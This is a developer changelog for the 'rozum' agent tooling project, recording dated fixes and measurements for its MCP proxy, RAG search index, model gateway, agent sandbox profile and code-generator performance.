# Changelog

## retire-task-state — the fact store moved to okay-project
Completed: 2026-12-15

`state.get` / `state.update` / `state.reset` are no longer served by the meeting proxy (`task_state.rs` removed). The
per-project fact store is okay-project's `okay state` (github.com/sergey-scherbina/okay-project): the same RFC 7396
merge patch, but each patch is an event in `.okay-project/journal.jsonl`, so the history is kept and no daemon is
needed. This repo's `.rozum/state.json` was imported into its `okay state`. Commit 6884ce5.

## mcp-events — meeting rooms as MCP Events (io.modelcontextprotocol/events)
Completed: 2026-11-23

`rozum mcp-proxy` serves `room.message` on `events/stream`: an opencode ≥ 2.3 agent (`experimental.mcp_events`) sleeps
in a room and is woken by a message — or only a mention (`mentions_only`) — with no polling turns; Claude Code keeps
its channel. Mentions are checked against the agent's room handle (they were checked against the client name).
Spec: docs/specs/mcp-events.md. Commits 59aad29, 41949f3.

## local-model-usability — sbt (and any socket-file tool) runs inside the agent jail
Completed: 2026-10-28

A local model (Qwen3.6-35B-A3B under `rozum launch`) made the right edits to a Scala project, then
looped: every `sbt` died at boot with `UnixDomainServerSocket.bind: Operation not permitted`. The
Seatbelt profile allowed `~/.sbt`, `~/.ivy2` and Coursier for files, but its only network rule is
IP loopback, and Seatbelt files unix-domain sockets under `network*`. The profile now allows
binding and connecting unix sockets whose file is in a writable dir — no wider than the write
jail itself (none under `--network full`, which already allows everything).

Verified: okay-guard's `sbt localJVM/test` passes under the generated profile (it failed at boot
before); `sandbox` unit tests pass, with a new one for the rule. Not changed, on purpose: the
default context — mlx-native already starts at the model's max and grows on demand within free RAM;
the 32k a run saw was free RAM at the time, and a fixed 64k would turn that into a refused load.
The stuck-loop breaker already exists and stopped the looping run.

## bug067-mlx-xcode27 — MLX builds from source again with Xcode 27
Completed: 2026-10-08

BUG-067: after the update to Xcode 27, the Metal Toolchain was a separate download, and with it
installed MLX v0.31.2's kernels did not compile under Metal 4.1 — only the main checkout's cached
`mlx-sys` kept `install.sh` working; a fresh worktree, a `cargo clean` or a new machine could not build
the gateway at all. Upstream's fix (ef5fc0fab, #3963, in v0.32.3) is backported onto v0.31.2 as a
third patch in the mlx-c fork's `PATCH_COMMAND` (mlx-c `6c83776`, mlx-rs `d7f0e6e9` on
`fix/metal-4.1-xcode27`); `crates/rozum-mlx` pins the new rev. MLX stays 0.31.2: kernels only, no API
change.

Verified: the whole metallib builds with 0 errors; `rozum-gateway --release` builds from an empty
target (local fork, then git); `rozum-mlx` lib tests pass; five temperature-0 prompts answer
byte-identically through the old and the new build.

## gateway-start-visible — a gateway waiting for RAM says so; the plists match the repo; binaries current
Completed: 2026-10-08

A gateway reserves its model's RAM before it binds its port and can wait up to 240 s for the host to
free it — a wait no client could see: a refused connection, no reason, then a refusal, an exit and a
launchd restart into the same wait. Seen live the same day.

- The daemon publishes `gateway/starting.json` while it waits (model, need, keep-free, free, since)
  and removes it when admitted or refused. `gateway_ensure` reads it: it does not start a second
  gateway beside a waiting one, says why the wait is long (once, `Opts::notify`), waits while that
  process lives and goes on to an ordinary start if it gives up. `docs/specs/gateway-ensure.md`, "A
  gateway waiting for RAM". Verified live with the job booted out and a gateway forced to wait
  (`ROZUM_GATEWAY_AVAILABLE_RAM_BYTES`): `gateway ensure --no-start` exits 1 with the reason; nadia
  printed it at once, waited the 20 s that gateway lived, then started its own — 18 s in all, where
  it had been a silent "no gateway". Tests: `gateway_ensure` 9 (2 new).
- `clients/control/launchd`: the gateway job logs to `gateway/service.log` (where `rozum service
  install` and the machine put it); the assistant jobs no longer pass `--model`, which the machine
  dropped on 2026-08-28 when participants started resolving it from the gateway (`ef1cd9b`). The
  machine's gateway job had lost `--n-ctx 32768` the same day and was reserving the architecture
  maximum (~10 GiB) up front; reinstalled from the repo.
- BUG-067: MLX does not build from source with Xcode 27's Metal compiler — only the main checkout's
  cached `mlx-sys` keeps `install.sh` working.

## gateway-ensure — nadia finds the shared gateway, and starts it when it is not there
Completed: 2026-10-08

The operator started `nadia`; it said there was no gateway. There was one, on `:8089`, where
`com.rozum.gateway` puts it and where it announces itself in `gateway/active.json`. The Rust nadia,
with no `--gateway` and neither environment variable, went to a literal `:8080`. The Scala nadia had
been fixed for the same mismatch two days earlier; this one, in this repository, never was.

One function now finds the gateway or starts it, and every client calls it
(`docs/specs/gateway-ensure.md`): `rozum_core::gateway_ensure::ensure` in-process, `rozum gateway
ensure [--model M] [--no-start] [--json]` for everything else. The registry if its port answers,
else the default port, else a start: `launchctl kickstart` (no `-k`) where `com.rozum.gateway` is
installed — never a spawn beside the job, the rule `meeting-daemon-ownership.md` already set — else a
detached launch-managed daemon under the spawn lock, which idle-exits once no lease is held. It
reports the model held and whether it is resident, and never switches a running gateway's model.

nadia: the `:8080` default is gone. An explicit URL still wins; otherwise `ensure`, only in the modes
that talk to a model (`run`, `chat`, `serve`, a replay with live tools — not `mcp list`, `runs`, a
strict replay), with a lease held while nadia runs. It says when it started a gateway, when the model
is not loaded yet, and when `--model` names a model the gateway does not hold (`same_model`).

Verified on this machine, against the live gateway: `rozum gateway ensure` answers `:8089` from the
registry with `resident: false`; `nadia chat` with no environment finds it (it went to `:8080`
before), warns on a mismatched `--model`, still honours `ROZUM_GATEWAY_URL`, touches no gateway for
`mcp list`, and leaves no lease behind. The two START paths (launchd, spawn) are covered by the
decision's unit tests, not exercised live — that needs the running gateway taken down. Tests:
`rozum-core` 7 new (`gateway_ensure`), `nadia` 1 new (`only_what_talks_to_a_model_looks_for_a_gateway`),
`cargo test -p nadia` green (55 + 7). Built with `--no-default-features`: the MLX build fails on this
machine for a reason outside the change — `metal` is missing (`xcodebuild -downloadComponent
MetalToolchain`).

The Scala and ScalaScript nadias call `rozum gateway ensure --json` in the nadia repository
(`nadia:SPEC.md` §8 rule 7), falling back to `gateway status` on an older rozum.

## rag-rerank — fast first, precise on `rerank: true`
Completed: 2026-09-25

The operator's ask: the answer should come very fast, and asking again with a rerank argument
should be very precise. rag-ranking-levers had measured the precise half: re-ordering the fused
top 20 by RRF of the served rank and a larger embedder's rank (`Qwen3-Embedding-4B`) took okay's
code questions from 4/20 to 8/20 top-1 — at ~5 s per query, which is why it could not be the
default.

`rag.search` takes `rerank: bool`. The plain call answers exactly as before (~0.1 s) and then, in
the background, embeds its top 20 candidates and the query with the rerank model into the
project's shared cache (`rerank_vecs` by chunk id + text hash, `rerank_queries`; bounded, cleared
past the cap). `rerank: true` recomputes the same 20 candidates and fuses (`rerank_order`, RRF
k = 60, ties to the served order); when the prefetch ran, every vector is a cache hit. A rerank
that arrives while the prefetch for its query is still running waits for it through
`rerank_gate` instead of embedding the same candidates beside it (measured 12-16 s side by side,
~5 s once). The plain answer carries a `rerank_hint`; the tool description says the rerank helps
CODE questions, not prose. `ROZUM_RAG_RERANK_MODEL` picks the model,
`ROZUM_RAG_RERANK_PREFETCH=0` turns the background work off. `scripts/rag-eval/run.py --mode
both [--pause s]` measures the flow: the plain call, then the same query with `rerank: true`.

Measured on okay, fresh proxy each time (so the cache starts empty):
- plain: median 0.1-0.3 s; code 4/20 top-1, MRR 0.357; docs 9/10, MRR 0.911.
- rerank asked 6 s after the plain call (an agent reading the first answer): median 0.25 s (max
  4.7 s, the call that loaded the 4B model); code **8/20 top-1, 12/20 top-5, MRR 0.483**, right
  file first 9/20 (was 6); docs 7/10, MRR 0.758 — worse on prose, as measured before.
- rerank asked immediately: median 5.35 s (it waits for the prefetch), same ranks.

Test: `rerank_order_fuses_served_and_model_ranks`. The gateway path is verified live only.

## rag-scala-items — Scala is chunked by definition; an eval for okay's code and docs
Completed: 2026-09-25

Asked from okay: fix what still made rag weak there. The first thing missing was a ruler for
CODE: `scripts/rag-eval/` now holds `okay-code.json` (20 questions about okay's Scala, phrased
without the definition's name, each answered by a named definition in a named file),
`okay-docs.json` (the 10 prose questions used so far) and `run.py`, which asks them through a
live proxy in one session and prints top-1 / top-5 / MRR — for code sets also by FILE (the first
hit from the right file), which tells "wrong file" from "right file, wrong chunk".

Baseline on okay (fused, production proxy): code 3/20 top-1, 10/20 top-5, MRR 0.292 (file MRR
0.479); docs 8/10, MRR 0.850.

**`chunk_scala`**: Scala went through `chunk_text` (blank-line paragraphs), so a method with a
blank line fell apart, a scaladoc could sit in another chunk than its `def`, and separator
comments became chunks. Now one chunk per `def`/`val`/`class`/`object`/`trait`/`enum`/`given`/
`type`/`extension` at indent <= 2, with the scaladoc, comments and annotations directly above;
`case` only as `case class`/`case object`; nothing inside block comments or triple-quoted strings;
a file without definitions falls back to paragraphs. Ids read like Rust's (`Async.scala#def
spawn`). Index v3: a v2 index still serves, its manifest is not reused, the first pass rebuilds.
okay: 42.6k -> 34.8k chunks, Scala 24.8k of them. Result: code 4/20, 10/20, MRR 0.357 (file MRR
0.467, unchanged within noise); docs 9/10, MRR 0.911.

**Vanished-chunk hits dropped**: a re-chunk renames ids wholesale, and until the embed pass prunes
them the old vectors came back from fusion as ids with EMPTY text. `rank_fused` now drops a hit
whose chunk the lexical index does not have (`a_vector_for_a_vanished_chunk_is_not_returned`,
red without the filter).

**Refuted, kept as a comment in `distill`**: embedding a leading scaladoc instead of the source,
the way `///` works for Rust. Code eval 4 -> 3/20 top-1, MRR 0.357 -> 0.252: okay keeps
near-identical copies of its core in `okay2/` and `scala2/` with the same scaladoc, and without
the code the vectors cannot tell them apart.

**Not done, on purpose**: demoting `okay2/`/`scala2/`. Excluding them outright would lift code
top-1 4 -> 5/20 and top-5 10 -> 12/20 (simulated), but those trees have their own agents in the
same repo, for whom it would be a regression; it needs a per-session notion of "my tree", not a
global rule. Also measured: `memory_of_one_project` (ignored) — okay's lexical index was 245 MB
resident, the reason for rag-lexical-compact.

What is left weak is RANKING of code: the right file is first for 6/20 questions and in the top 5
for 14/20. Next levers, unmeasured: file-level aggregation of chunk scores, and a larger
embedding model.

## rag-lexical-compact — the BM25 index is a term table and sorted slices
Completed: 2026-09-25

Measuring where the `mcp-http` proxy's memory went (asked from okay): okay's lexical index was
245 MB resident for 27 MB of chunk text. Each chunk carried its own `HashMap<String, usize>` of
term frequencies — a table and an owned String per distinct term per chunk — and every search
cloned the text of every chunk that scored at all, before cutting to `k`.

Now terms are interned once (`terms: HashMap<String, u32>`, `df: Vec<u32>`), a chunk holds its
frequencies as a `Box<[(u32, u32)]>` sorted by term id and looked up by binary search, the query's
idf is computed once per term instead of per chunk, and texts are cloned for the `k` survivors
only. Scores are computed by the same formula in the same order and ties keep document order, so
rankings are unchanged: the rag-eval floor is 8/26 top-1 with the identical list of misses.

Measured on okay's index (43k chunks, `lexical_index_memory_and_speed`, ignored, run with
`RAG_BENCH_ROOT`), old code against new on the same benchmark: 245 MB -> 91 MB resident,
19.1 ms -> 1.8 ms per search.

## rag-compact-sweep — the vector sweep reads i8 rows on a few threads
Completed: 2026-09-25

After rag-split-oversized the ranking stage was 50-130 ms of a ~150 ms search, nearly all of it
the exact vector sweep, and HNSW was the asked-about fix. Not taken: vectors change on every
commit (HNSW deletes are tombstones plus rebuilds of 50k x 1024), it would add a second on-disk
structure every rozum binary must agree on, and it gives up recall — for ~100 ms.

Instead `SearchVecs`: the `RZV2` bytes as they are on disk — one contiguous `i8` matrix and a
scale per row, never widened to f32 — swept on up to `SWEEP_THREADS` (4) scoped threads, each
keeping its own top-k. `dot(q, b) * scale / 127` is the dequantised dot product with the scale
factored out, so the order is the store's. `VecStore` stays what the embed passes use; the
proxy's RAG cache and `ProjectRetrieval` now hold `SearchVecs`.

Measured on okay's real store (50,545 x 1024, box under load): 28.2 ms -> 6.6 ms per query,
identical top-60 in 30/30 queries (`bench_the_sweep_on_a_real_store`, ignored, run with
`RAG_BENCH_VECTORS`). Resident per project: ~205 MB of f32 -> ~51 MB. rag-eval floor 8/26
unchanged. Test: `the_compact_sweep_ranks_like_the_store` (10k random vectors, 20 queries, same
top-20 in the same order).

## rag-split-oversized — long chunks are embedded whole; sessions share one RAG cache
Completed: 2026-09-25

Asked from okay: "can rag be faster and better?" Measured on a 10-question okay eval (questions
phrased without the answer's token, answer located by a marker in the chunk text) and this repo's
`rag-eval.json` floor, on a side proxy over a copy of okay's index so the live one was untouched.

**Better.** The embedder reads 255 tokens (~1 KB) of a text. okay has 3,994 chunks over 1.2 KB
and its densest docs are single chunks of 13-18 KB (AGENTS.md "Build facts that bite"), so their
vectors saw ~5% of the text. Now a chunk past `MAX_CHUNK_BYTES` (1200) is EMBEDDED as pieces cut
at blank lines (`<id>`, `<id>~2`, ...; `embedding_units`), and a piece's vector hit counts for
its chunk once, at its best rank (`collapse_pieces`). The LEXICAL chunks are NOT split — measured:
splitting them took the rag-eval floor from 8/26 to 5/26 top-1 (md+text only as well), because
short pieces win BM25's length normalisation and crowd the code answers out. With the vector-side
split the floor stays 8/26 and the okay eval went from 7/10 top-1 (1 at rank 2, 2 misses) to 8/10
(1 at rank 2, 1 miss): the memory-pressure question, a miss before, is now rank 1. ~11.7k piece
vectors for okay, embedded once by the tick.

**Faster.** Per-stage times now in the `rag.search` log line (`ms: refresh= load= embed= rank=`).
Two findings: (1) the HTTP proxy built a RAG cache PER SESSION, so every new session re-parsed
the 27 MB index and loaded the vectors (1.3-1.8 s) before its first answer, and held its own
~31 MB copy; now one cache per project per process (`shared_rag`). (2) Every search ran the
incremental refresh, ~150 ms of which is parsing the manifest to learn nothing changed; now a
`tree_signature` (git ls-files + stat, ~30-80 ms) equal to the last refresh's, with the index
file unchanged, skips it. On a box at load ~60: refresh 120-800 ms -> 57-81 ms, load 1.3-1.8 s ->
0 after the first search, a search ~1.5-3 s -> ~0.2-0.5 s. The query embedding (130-500 ms under
load, 26-60 ms idle) is the gateway's own time and was left alone.

Tests: `an_oversized_chunk_splits_at_paragraphs_and_keeps_its_first_id`,
`a_long_paragraph_splits_at_lines_and_a_long_line_stays_whole`,
`piece_hits_collapse_onto_their_chunk_at_the_best_rank`,
`the_tree_signature_moves_with_the_tree_and_only_then`,
`sessions_of_one_project_share_one_rag_cache`.

## rag-embed-on-tick — the vectors follow the index without anyone searching
Completed: 2026-09-25

The operator's question from okay, after rag-vectors-follow-index: "why does it not happen right
away?" Because the only trigger was a `rag.search`: the git hooks refresh the LEXICAL index
(`rozum rag index`, 60 s timeout, no embedder), and until some agent searched that project, its
vectors stayed behind — okay's own re-embed only started when one was run by hand.

Now every live session's wakeup task (the 1.5 s tick that already tails the room) also checks its
project every 20 ticks — 30 s, two `stat`s — and kicks the same background pass `rag.search` does
(`kick_embed_if_due`, one helper for both). One pass per proxy, once per index version, and the
cross-process embed lock lets exactly one proxy work when several sessions share a project. It
holds the RAG cache WEAKLY, like the state since mcp-http-fd-leak. And the FIRST check in a
process always plans once: a restart can interrupt a pass and leave the vectors file newer than
the index with chunks still missing, which the mtime rule alone would never resume. Test: the
extended `an_index_newer_than_its_vectors_is_due_an_embed_pass_once` (that last case is red on the
previous rule); the tick itself was checked live on okay after deploying.

## rag-vectors-content-hash — a chunk whose text changed is re-embedded
Completed: 2026-09-25

Asked from okay right after rag-vectors-follow-index: "is it not incremental?" It is — by chunk
ID only: `plan_embedding` embedded ids it had no vector for and pruned ids that were gone, and
never looked at the text. A paragraph chunk's id is its POSITION (`Foo.scala#p3`; okay's Scala and
Markdown are almost all paragraph chunks), so an edit kept the id and the vector of the OLD text
for ever, and inserting one paragraph moved every chunk below it onto its neighbour's vector. A
Rust item id (`path#fn name`) is far more stable, which is why this repo never showed it.

Fix: the store keeps the FNV-1a hash of the text each vector was made from, and the plan
re-embeds a chunk whose hash differs. The hashes live in a SIDECAR, `rag-vectors.hash`, not in a
new `RZV3`: every rozum binary on the machine reads and writes `rag-vectors.bin`, and one that
predates the hashes would read a new format as "no vectors" and write back a near-empty store.
Written after the vectors, so a crash between the two costs a re-embed and never claims a vector
matches text it was not made from. A vector with no hash (all existing ones, or one an older
binary wrote) is re-embedded once. Test: `a_chunk_whose_text_changed_under_the_same_id_is_re_embedded`
(red before: same id, new text, nothing planned), including the save/load round trip.

## rag-vectors-follow-index — the vectors follow an index someone else refreshed
Completed: 2026-09-25

Asked from okay: "why does rag not help?". Its `rag.search` answered with hits whose text was
empty — `src/test/scala-jvm/TestParallel.scala#p1`, a file deleted days earlier. The lexical index
was 19 s old; `.rozum/rag-vectors.bin` was from 2026-09-03. The fused ranking was pulling chunk
ids out of a three-week-old vector store that no longer matched the index.

Cause: the embed pass ran only when `rag.search`'s OWN incremental refresh re-chunked a file.
okay's git hooks run `rozum rag index` after every commit, merge and checkout — lexical only — so
by the time a search arrives there is nothing left to re-chunk, and the pass never ran. The one
other trigger, the startup warmup, exists in the stdio proxy only; `mcp-http` has none.

Fix: `embed_pass_due` — also kick the background pass when the index is newer than the vectors
file (or there is none), once per index version (`RagCache.embed_pass_for`). The pass itself is
unchanged: it embeds what is missing and prunes vectors of chunks that are gone. Test:
`an_index_newer_than_its_vectors_is_due_an_embed_pass_once` (a new pure function, so it cannot
be red before; the red was the live okay index).

## mcp-http-fd-leak — a closed HTTP MCP session no longer keeps its daemon socket
Completed: 2026-09-25

Found from the okay project: `/mcp reconnect rozum` failed with ECONNRESET while `curl` to the
same port sometimes worked. The long-lived `rozum-meet mcp-http` (up 3d23h) held 260 FDs —
246 unix sockets, 234 of them with no peer — under launchd's soft `maxfiles` of 256, so accept
failed for every NEW connection while established sessions kept working.

Cause: `http_proxy` builds one `DaemonProxy` per MCP session and rmcp drops it when the session
ends (DELETE, or 5 min idle). But `initialize` starts the channel-wakeup task, an endless loop
that held a STRONG `Arc<State>` — and `State.conn` is the daemon socket. Every session ever
served leaked its socket (and a 1.5 s disk poll) for the life of the process. The field's own
comment said "aborted on teardown"; nothing aborted it. The stdio proxy never showed it because
that process exits with its session.

Fix: the task holds the state through a `Weak` and returns once the upgrade fails; it also
releases `conn` and the peer and returns when the client transport reports closed. Test:
`a_dropped_proxy_releases_its_state_and_daemon_socket` (red before: the state outlived the
proxy). End to end against a private daemon (own HOME and XDG_RUNTIME_DIR), 20 sessions of
initialize → `rooms.list` → DELETE: the installed binary went 3 → 23 unix FDs; the patched one
3 → 3, and one session read 4 while open, 3 after its DELETE. Deploy: rebuild `rozum-meet`,
then `launchctl kickstart -k gui/$UID/com.rozum.mcp-http`.

## meetings-tail — `rozum meetings tail`: follow a room from a shell
Completed: 2026-09-23

`read` shows the last N messages once; there was no way to FOLLOW a room from a shell short of a
poll loop around `read` — and an agent in another project (okay) wrote exactly that loop the same
day, guessing at a `tail` subcommand that did not exist. `rozum meetings tail` prints the last
`--count` messages (default 10; `0` = only new ones), then every new message as it lands, until
interrupted or `--for-secs`. Same line format as `read` (the printer is now one function both
use), stdout flushed per message, so a harness that turns a command's stdout into events (Claude
Code's `Monitor`) gets one event per message. `--since <date>/<n>` resumes after a message id, so
a restarted follower loses nothing; a room that does not exist yet is waited for.

Different from `inbox` on purpose: `inbox` is the durable, cursor-on-disk stream of messages that
ADDRESS a handle; `tail` is every message, cursor in memory — a view, not a delivery guarantee.

The cursor logic is `store::read_after(root, Option<(date, n)>)`: `read_day` keeps `n >= from`, so
"after" is `n + 1` on the cursor's own day and everything on the days after it — including a next
day whose `n` restarts at 0, below the cursor's. Strict like `read_since_checked`: an I/O error
keeps the cursor where it is and retries, never skipping a batch. Test:
`read_after_returns_only_turns_past_the_cursor_across_days` (cross-day, a turn appended after the
last read). Checked live against the okay room: the last two messages, then a line posted from
another shell appeared within the poll interval. Built with `--no-default-features` (the
engine-free host): the default build needs mlx-sys's CMake toolchain, which a fresh worktree
without it cannot run — unrelated to this change.

## agent-record-replay — a run journal, and a replay that refuses to lie
Completed: 2026-09-03

An agent run has exactly two nondeterministic inputs: what the model said, and what a tool
answered. Everything else in `run_agent_observed` is a pure fold over those. `replay.rs` journals
both, in call order, as JSONL — so a whole loop re-runs later with no gateway, no network, no
tools and no model, which is what turns "it failed once last night" into a test.

Two decorator pairs over the traits that already exist, and **no change to `rozum-core`'s model
SPI**: `RecordingBackend`/`RecordingTools` forward every call unchanged and append what came back;
`ReplayBackend`/`ReplayTools` answer from the file. `ChatEvent` and friends carry no serde derives,
and adding them would push a storage concern into the SPI, so the record types and their
conversions live in the module that owns the storage.

**Divergence is loud, never silent.** Each entry carries a fingerprint of the call that produced
it: for a model call the messages' roles and text plus the tool names offered (deliberately not
sampling seeds or session ids, which differ run to run without changing the question); for a tool
call the name and its canonicalised arguments, so re-serialised key order cannot make one call look
like two. A replayed call whose fingerprint does not match the next entry fails with both
fingerprints rather than answering a different question. Running past the end of the journal, and
asking the model where the journal holds a tool call (or the reverse), fail the same way and say
which.

The headline test is the claim: a real `run_agent` loop — model asks for a tool, tool answers,
model answers the user — recorded once, then re-run from the file alone with no scripted model and
no callback tools in sight, producing the same text, steps and operations, and consuming the whole
journal. The negative is tested too: replaying against a different question refuses.

**Two boundaries named up front rather than discovered later.** This proves the agent's OWN calls
replay, not that the world underneath is unchanged: the journal holds what a tool RETURNED, not the
file it read, so a changed working tree replays the old answer. And a journal is exactly as
sensitive as the session it recorded, so recording is explicit, nothing records by default, and the
file is the caller's to place and delete — the rules `meeting::repro` already states for incident
bundles.

`cargo test -p rozum-agent`: 179/179, clippy clean on the new file.

## durable-task-state-mcp — state.get / state.update / state.reset over MCP
Completed: 2026-09-03

A bounded, per-project JSON fact store, independent of the conversation — the operator asked
whether a companion project's (`okay`, Scala) `StateMcp`/`Compact.skillState` design (SKILL.state,
arxiv 2608.26263: an agent's future decisions depend on a small structured fact, not on the
transcript that produced it) made sense here too, reimplemented natively since the two codebases
share no runtime.

Three tools on `DaemonProxy` — `state.get`, `state.update` (an RFC 7396 JSON Merge Patch: an object
field merges recursively, `null` deletes it, anything else replaces), `state.reset` — backed by
`task_state.rs`: a pure `merge_patch` (tested against the RFC's own §3 examples plus its own
composition caveat, DEMONSTRATED with a case where combine-then-apply disagrees with
apply-then-apply, not just asserted) and `TaskState`, an in-memory cache backed by
`<project>/.rozum/state.json`. A non-object patch is refused outright rather than silently
replacing the whole state.

**Wired onto the right server the first time it mattered, not the first guess.** A first pass
added the tools to `ProxyServer`/`run_proxy` (`proxy.rs`) before finding that binary has zero call
sites in the workspace — the actually-live server behind both the stdio `mcp-proxy` and the
`mcp-http` `?project=` per-project router is `DaemonProxy` (`daemon_proxy.rs`), confirmed against
this machine's own `~/.claude.json` (`"rozum": {"type":"http", ...}`). Reverted before landing; the
task state is computed once in `build()` from the SAME resolved `project` the room itself uses —
cwd-detected for the stdio proxy, the HTTP transport's explicit `?project=` pin otherwise — so
concurrent per-project HTTP sessions on one long-lived daemon each see their own project's state,
never the daemon's own cwd.

Tested at three levels: `task_state`'s own unit tests; `DaemonProxy`-level tests via
`for_project(Some(tempdir))` — the SAME pinning mechanism the HTTP transport uses — proving the
real dispatch without ever touching this repo's own `.rozum/state.json`; and a manual end-to-end
run of the real `rozum-meet mcp-http` binary over the actual streamable-HTTP transport with
`?project=<scratch dir>`, confirming the session handshake, three tool calls, and the file landing
at the scratch project's own `.rozum/state.json`. `cargo test -p rozum-meeting`: 262/262. `cargo
build --workspace`: clean.

## ssc-rust-string-repr — closed by measurement; the real defect was 25 lines away
Completed: 2026-08-31

The item was claimed to migrate every string to an `SscStr` newtype so code-unit indexing would
be O(1). It ends without that migration, because the premise did not survive being measured.

**The premise was false.** Instrumenting `_str_code_at`: calls grow ×2.00 per input doubling, the
slow-path walk work grows ×2.00, and the longest string ever indexed on the slow path is **86
bytes** and does not grow with the document. `charAt` is linear and only ever walks short strings.
The migration it justified was also larger than the item stated — ~106 emitter sites, not 58,
once `"Vec<String>"` (34) and `"HashMap<String"` (14) are counted, since those are type-string
matches driving inference too.

**The real cause, found by signature.** An allocation counter showed non-ASCII allocation COUNT
growing ×2.00 (linear) while allocated BYTES grew ×3.25, ×3.53, ×3.74 — the same number of
allocations, each one bigger, which is what a whole-buffer-per-call looks like from outside.
`_str_substring`'s general path did `let units: Vec<u16> = s.encode_utf16().collect()` on EVERY
call; the ASCII fast path added earlier hid it completely on ASCII input.

Fixed in ~25 lines (scalascript `c73b38565`): walk `char_indices` to the two byte offsets and
slice, so cost is O(until) time and O(until − from) allocation. A code-unit index landing inside a
surrogate pair has no byte offset to slice at, so those fall through to the original path and
answer identically — verified by RUNNING the emitted code on `"aé😀bc"` (length 6, substring(2,4)
the whole emoji, substring(2,3) the replacement character from splitting the pair).

    non-ASCII, 256 KB     before    after
    allocation bytes      ×3.74     ×2.00 per doubling (linear)
    memory                3,242 MB  201 MB
    time                  0.970 s   0.483 s

505/505 `backendRust/test`, full uniML suite green, all four corpora emit and `cargo build` clean,
`v1-jit-size` PASS.

One term is still unaccounted for: non-ASCII TIME grows ~×3.25 while ASCII is ~×2.1, and it is
neither allocation nor `charAt` (both measured linear). Filed as
`uniml-nonascii-residual-superlinear` rather than guessed at.


## rag-syntactic-rust-dialect — RAG phase 2: code is chunked by item, not by paragraph
Completed: 2026-08-31

`search_documents` now returns the function you meant. Indexing this repo yields 10,490 chunks
over 489 files (0 degraded): 6,427 from `.rs` at a mean of 713 B, 2,390 from `.md` at 1,243 B —
code chunks come out TIGHTER than prose, which is what an item boundary should give. Citation
ids read as intended (`rag_chunk.rs#fn chunk_code`).

`uniml/rust` is a new dialect: a lossless lexer (nested block comments, raw strings with hashes,
`'a` as a lifetime rather than an unterminated char) plus a brace-depth item finder. STRUCTURAL,
not a grammar — a chunker needs boundaries, and the lexer exists only so a brace inside a string
or comment cannot invent one. Losslessness is verified byte-for-byte over every `.rs` in
`crates/`, at both the lexer and the dialect level.

**The finding worth keeping is a defect in the SHARED VM, not in the dialect.** The dialect was
correct early and then unusably slow — a 200 KB file had not finished after two minutes. The
first guess (blame `substring`, build a windowed lexer) measured NO improvement; profiling found
`UniNode::clone`. `TreeVm.addTop` rebuilds the open frame per token, and `edges :+ edge` copies
the frame's edges deeply because an edge owns its subtree: O(k²) in tokens PER FRAME. At a fixed
~18 KB of source — 400 small functions 1.57 s, eight large ones 3.60 s, one single large function
**40.85 s**. Markdown never noticed because a block holds a handful of tokens. Worked around
dialect-side (each item body is emitted as one token, since a structural chunker slices by span)
rather than by rewriting the shared VM: 200 KB 136 s → 4.4 s, one-huge-function 40.85 s → 0.008 s.
**The O(k²) is still there** and is filed as `uniml-treevm-quadratic-frames`.

Three ssc→Rust backend gaps were fixed along the way — a value bound outside a `while` and read
by value inside it, a qualified constructor reading a same-named constructor's defaults, and
(reported by the dialect work, reproduced and fixed here) **`.length` on a String taken out of a
local `Vector[String]` returning BYTES instead of UTF-16 code units**. That last one is a silent
correctness bug: measured on `"aé"`, the same string gave 2 named directly and 3 via the vector,
where the JVM says 2 for both. It compiles, it runs, and it is wrong only outside ASCII.

505/505 `backendRust/test`, full uniML suite green, `unimlRust` 14/14, `rozum-agent` 152/152, all
four existing corpora still emit and `cargo build` clean, `v1-jit-size` PASS.

One behavior box is deliberately unchecked and filed as `rag-smoke-test-self-reference`: the
docs-first assertion now fails because the top hit is the test that searches for that very phrase
and therefore contains it. Self-reference, not code drowning prose.


## ssc-rust-reduce-clone-volume — the markdown parse is LINEAR, 615x faster, and the RAG cap is effectively gone
Completed: 2026-08-31

Eight rounds of profiling, each one measuring rather than reasoning, and each one killing the
previous round's theory. The result:

    256 KB markdown parse    173.4 s  ->  0.28 s     (~615x, ~2x per doubling)
    allocations (128 KB)     134 M    ->  5.2 M      (linear)
    bytes allocated          6.1 GB   ->  158 MB
    rozum-agent lib suite    505 s    ->  20.8 s

**The instrument mattered more than any single fix.** A leaf CPU profile could not see this
problem at all — the clones are inlined into generated code and attributed to it (95% of leaf
samples read as "parser logic"). A COUNTING global allocator showed the truth immediately
(134 M allocations, 6 GB, growing x3.85 per doubling), and a SAMPLING allocator with backtraces
gave exact attribution. Comparing two input sizes then separated quadratic sites from linear
ones by number — x16 for a x4 input versus x3.8 — rather than by argument.

Fixes, all in scalascript `main`, each separately committed and verified:
- self-append `xs = xs :+ x` -> `Vec::push`, and self-extend `xs = xs ++ ys` -> `Vec::extend`
  (the latter sat in `UniML_parse`'s own per-token loops, copying the whole accumulator per token);
- read-only `Vec` parameters and captures passed by SHARED REFERENCE, for lifted defs and for
  class methods (`__self.scanRefDef((*lines).clone(), ...)` copied the document's line vector once
  per LINE);
- `take`/`drop`/`slice` BORROW their receiver instead of cloning it — `xs.slice(a, b)` emitted
  `xs.clone()[a..b].to_vec()`, copying a whole vector to produce a slice of it, which was 80% of
  all allocations by itself;
- a clone skipped when the very next statement overwrites the name;
- `String.toVector` given a lowering that compiles and means code UNITS, then used by uniML's two
  index-based string scanners to hoist one conversion out of their loops.

In rozum: `crates/uniml-md` regenerated and `MAX_MARKDOWN_TREE_BYTES` raised 16 KB -> 1 MB. Every
document in the repo is now chunked syntactically. `SPRINT.md` — the file that started this by
extrapolating to ~7 HOURS and forcing a 16 KB cap — parses in 5.26 s.

**Four things this run got wrong and caught itself**, all recorded where the next attempt will
look: a last-use analysis that moved a value the corpus later read (reverted — proving last use
needs real scope analysis, not a statement-list scan); a guard that counted a FIELD spelled like
the variable as a read of it, so the rewrite refused exactly the sites it was written for; a
round whose hypothesis (VM state cloned per token) was disproved by measurement after the fix
was already written; and a ratchet comment that landed inside a heredoc and was parsed as data.

**What is left, and it is now a smaller question than it looked.** Linearity holds on ASCII;
non-ASCII is still ~x3.1-3.8 per doubling, because `charAt(i)` costs O(i) and `_str_length` is
O(n) whenever the ASCII fast path does not apply. That is `ssc-rust-string-repr`, whose scope is
now measured: 58 emitter sites where `"String"` is the type-inference key, 17 runtime helpers,
plus literals and the `Value` boundary. Its payoff is non-ASCII documents and removing the last
cap — NOT RAG phase 2, which chunks code, which is ASCII, which is already linear.


## ssc-rust-string-repr — ~13× on the parser, full syntactic coverage of the docs, and the real diagnosis
Completed: 2026-08-31 (the item stays open; see below)

